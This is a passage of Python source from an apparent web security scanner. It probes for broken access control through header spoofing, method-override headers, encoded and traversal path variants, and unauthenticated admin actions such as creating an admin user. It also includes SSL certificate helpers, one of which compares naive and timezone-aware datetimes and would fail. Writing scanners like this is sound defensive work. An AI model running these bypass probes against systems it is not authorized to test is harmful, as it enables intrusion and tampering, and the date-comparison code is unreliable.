                    service_name="scanner",
                    details=details,
                    recommendations=(
                        "Never trust client-supplied headers for authorization; "
                        "validate X-Forwarded-For only from trusted proxies; "
                        "implement defense-in-depth access controls"
                    ),
                )

            tasks = [
                _probe_header_bypass(endpoint, method, headers)
                for endpoint, method in admin_endpoints
                for headers in bypass_headers
            ]
            results.extend(await asyncio.gather(*tasks))

            # --- 3. HTTP method override bypass ---
            method_override_endpoints = [
                ("/api/admin/", "Admin panel"),
                ("/api/admin/users/", "Admin user list"),
                ("/api/users/1/", "User resource"),
                ("/api/users/1/delete/", "User deletion"),
                ("/api/settings/", "Settings"),
            ]

            override_methods = self.payload_db.get_http_method_override_values()

            for endpoint, label in method_override_endpoints:
                for override_method in ["GET", "PUT", "DELETE", "PATCH"]:
                    test_id = f"{scan_id}-bac-methov-{uuid.uuid4().hex[:16]}"
                    resp = None
                    elapsed = 0.0
                    t0 = time.time()
                    try:
                        # Send POST with method override header
                        resp = await client.make_async_request(
                            "POST", endpoint,
                            headers={
                                "X-HTTP-Method-Override": override_method,
                                "X-HTTP-Method": override_method,
                                "X-Method-Override": override_method,
                            },
                        )
                        elapsed = time.time() - t0
                        code = getattr(resp, "status", 0)
                        body = getattr(resp, "text_content", "").lower()

                        if code in (401, 403, 404, 405):
                            status = TestStatus.PASSED
                            level = None
                            details = f"Method override rejected ({code}): POST→{override_method} on {endpoint}"
                        elif code == 200 and override_method in ("DELETE", "PUT", "PATCH"):
                            admin_content = any(k in body for k in [
                                "deleted", "updated", "success", "admin", "users",
                            ])
                            if admin_content:
                                status = TestStatus.VULNERABLE
                                level = VulnerabilityLevel.CRITICAL
                                details = (
                                    f"Method override bypass — POST→{override_method} accepted "
                                    f"on {label}: state-changing action performed"
                                )
                            else:
                                status = TestStatus.VULNERABLE
                                level = VulnerabilityLevel.HIGH
                                details = (
                                    f"Method override accepted — POST→{override_method} "
                                    f"returned 200 on {label}"
                                )
                        elif code == 200:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.MEDIUM
                            details = (
                                f"Method override bypass — POST→{override_method} accepted "
                                f"on {label} ({code})"
                            )
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"Response {code} for method override on {label}"

                    except Exception as e:
                        status, level, details = TestStatus.ERROR, None, str(e)

                    results.append(TestResult(
                        id=test_id,
                        category="Broken Access Control",
                        test_name=f"Method Override POST→{override_method} on {label}",
                        status=status,
                        vulnerability_level=level,
                        target_url=urljoin(config.target_url, endpoint),
                        method="POST",
                        payload=f"X-HTTP-Method-Override: {override_method}",
                        response_code=getattr(resp, "status", None),
                        response_time=elapsed,
                        service_name="scanner",
                        details=details,
                        recommendations=(
                            "Disable method override headers in production; "
                            "enforce access controls on the actual executed method; "
                            "return 405 for unsupported methods"
                        ),
                    ))

            # --- 4. Path manipulation for access control bypass ---
            path_bypass_variants = [
                # Case variations
                ("/api/Admin/", "Case variation /Admin/"),
                ("/api/ADMIN/", "Case variation /ADMIN/"),
                ("/Api/admin/", "Case variation /Api/"),
                # Trailing dot / special chars
                ("/api/admin./", "Trailing dot"),
                ("/api/admin../", "Double dot suffix"),
                ("/api/admin;/", "Semicolon in path"),
                ("/api/admin%00/", "Null byte in path"),
                ("/api/admin%20/", "Space-encoded path"),
                ("/api/admin%09/", "Tab-encoded path"),
                # Double URL encoding
                ("/api/%61dmin/", "Partial encoding (%61 = 'a')"),
                ("/api/admi%6E/", "Partial encoding (%6E = 'n')"),
                # Path traversal to reach admin
                ("/api/users/../admin/", "Path traversal to admin"),
                ("/api/public/../../admin/", "Double traversal to admin"),
                ("/./api/admin/", "Dot segment prefix"),
                ("//api/admin/", "Double slash prefix"),
                ("/api//admin/", "Double slash mid-path"),
                # Verb + path confusion
                ("/api/admin", "No trailing slash"),
                ("/api/admin//", "Double trailing slash"),
            ]

            for path, label in path_bypass_variants:
                test_id = f"{scan_id}-bac-path-{uuid.uuid4().hex[:16]}"
                resp = None
                elapsed = 0.0
                t0 = time.time()
                try:
                    resp = await client.make_async_request("GET", path)
                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    body = getattr(resp, "text_content", "").lower()

                    admin_indicators = [
                        "admin", "dashboard", "manage", "users",
                        "configuration", "settings", "panel",
                    ]
                    has_admin_content = any(k in body for k in admin_indicators)

                    if code in (401, 403, 404):
                        status = TestStatus.PASSED
                        level = None
                        details = f"Path bypass rejected ({code}): {label}"
                    elif code == 200 and has_admin_content:
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.CRITICAL
                        details = f"Path-based access control bypass — {label}: admin content exposed at {path}"
                    elif code == 200:
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.HIGH
                        details = f"Path bypass possible — {label}: returned 200 for {path}"
                    else:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Response {code} for path bypass: {label}"

                except Exception as e:
                    status, level, details = TestStatus.ERROR, None, str(e)

                results.append(TestResult(
                    id=test_id,
                    category="Broken Access Control",
                    test_name=f"Path Bypass: {label}",
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, path),
                    method="GET",
                    payload=path,
                    response_code=getattr(resp, "status", None),
                    response_time=elapsed,
                    service_name="scanner",
                    details=details,
                    recommendations=(
                        "Normalize URLs before access control checks; "
                        "use case-insensitive path matching; "
                        "strip encoded characters before authorization; "
                        "implement access control at the framework level, not via URL patterns alone"
                    ),
                ))

            # --- 5. Function-level access control (accessing admin functions) ---
            admin_functions = [
                ("/api/admin/users/", "GET", None, "List all users"),
                ("/api/admin/users/", "POST",
                 {"username": "probe", "role": "admin", "password": "Test123!"},
                 "Create admin user"),
                ("/api/admin/config/", "GET", None, "Read system config"),
                ("/api/admin/config/", "PUT",
                 {"debug": True, "maintenance": False},
                 "Modify system config"),
                ("/api/admin/users/1/ban/", "POST", {}, "Ban user"),
                ("/api/admin/users/1/role/", "PUT",
                 {"role": "admin"}, "Change user role"),
                ("/api/admin/export/", "GET", None, "Export all data"),
                ("/api/admin/import/", "POST",
                 {"data": "test"}, "Import data"),
                ("/api/admin/backup/", "POST", {}, "Trigger backup"),
                ("/api/admin/cache/clear/", "POST", {}, "Clear cache"),
                ("/api/admin/logs/", "GET", None, "View system logs"),
                ("/api/admin/metrics/", "GET", None, "View metrics"),
                ("/api/system/health/", "GET", None, "System health"),
                ("/api/system/info/", "GET", None, "System info"),
                ("/api/internal/debug/", "GET", None, "Internal debug"),
            ]

            for endpoint, method, json_body, label in admin_functions:
                test_id = f"{scan_id}-bac-func-{uuid.uuid4().hex[:16]}"
                resp = None
                elapsed = 0.0
                t0 = time.time()
                try:
                    resp = await client.make_async_request(
                        method, endpoint,
                        json_body=json_body,
                        inject_as="json" if json_body else "query",
                    )
                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    body = getattr(resp, "text_content", "").lower()

                    if code in (401, 403):
                        status = TestStatus.PASSED
                        level = None
                        details = f"Admin function correctly protected ({code}): {label}"
                    elif code == 404:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Admin function not found (404): {label}"
                    elif code in (200, 201, 204):
                        sensitive_data = any(k in body for k in [
                            "users", "config", "system", "debug",
                            "backup", "export", "log", "metric",
                            "password", "secret", "key", "token",
                        ])
                        if sensitive_data:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.CRITICAL
                            details = (
                                f"Function-level access control missing — "
                                f"{label} ({method} {endpoint}) accessible without admin privileges"
                            )
                        else:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.HIGH
                            details = (
                                f"Admin function accessible — {label} "
                                f"({method} {endpoint}) returned {code}"
                            )
                    else:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Response {code} for admin function: {label}"

                except Exception as e:
                    status, level, details = TestStatus.ERROR, None, str(e)

                results.append(TestResult(
                    id=test_id,
                    category="Broken Access Control",
                    test_name=f"Admin Function: {label}",
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, endpoint),
                    method=method,
                    payload=str(json_body) if json_body else None,
                    response_code=getattr(resp, "status", None),
                    response_time=elapsed,
                    service_name="scanner",
                    details=details,
                    recommendations=(
                        "Implement role-based access control (RBAC) at the framework/middleware level; "
                        "deny by default; verify admin role on every admin endpoint; "
                        "log and alert on unauthorized admin access attempts"
                    ),
                ))

        return results




    #--- SSL helper functions (blocking — run in executor) ---



def _ssl_connect(host: str, port: int, ctx: ssl.SSLContext) -> bool:
    """Attempt TLS handshake; return True if successful."""
    try:
        with socket.create_connection((host, port), timeout=5) as sock:
            with ctx.wrap_socket(sock, server_hostname=host):
                return True
    except Exception:
        return False


def _get_cert_info(host: str, port: int, ctx: ssl.SSLContext) -> dict:
    """Return certificate metadata dict."""
    with socket.create_connection((host, port), timeout=5) as sock:
        with ctx.wrap_socket(sock, server_hostname=host) as ssock:
            cert = ssock.getpeercert()

    not_after_str = cert.get("notAfter", "")
    not_after = (
        datetime.datetime.strptime(not_after_str, "%b %d %H:%M:%S %Y %Z")
        if not_after_str else None
    )
    now = datetime.datetime.now(datetime.timezone.utc).astimezone(__import__("zoneinfo").ZoneInfo("Asia/Kolkata"))
    days_remaining = (not_after - now).days if not_after else None

    issuer = dict(x[0] for x in cert.get("issuer", []))
    subject = dict(x[0] for x in cert.get("subject", []))

    return {
        "not_after": not_after_str,
        "expired": not_after is not None and not_after < now,
        "expiring_soon": days_remaining is not None and days_remaining < 30,
        "days_remaining": days_remaining,
        "self_signed": issuer.get("commonName") == subject.get("commonName"),
        "subject_cn": subject.get("commonName"),
        "issuer_cn": issuer.get("commonName"),
    }


#--- Recommendation helpers ---

def _sqli_recommendation(level) -> Optional[str]:
    if level is None:
        return None
    return (
        "Use parameterised queries / prepared statements; "
        "never concatenate user input into SQL; "
        "apply least-privilege DB accounts; "
        "enable WAF SQL injection rules"
    )
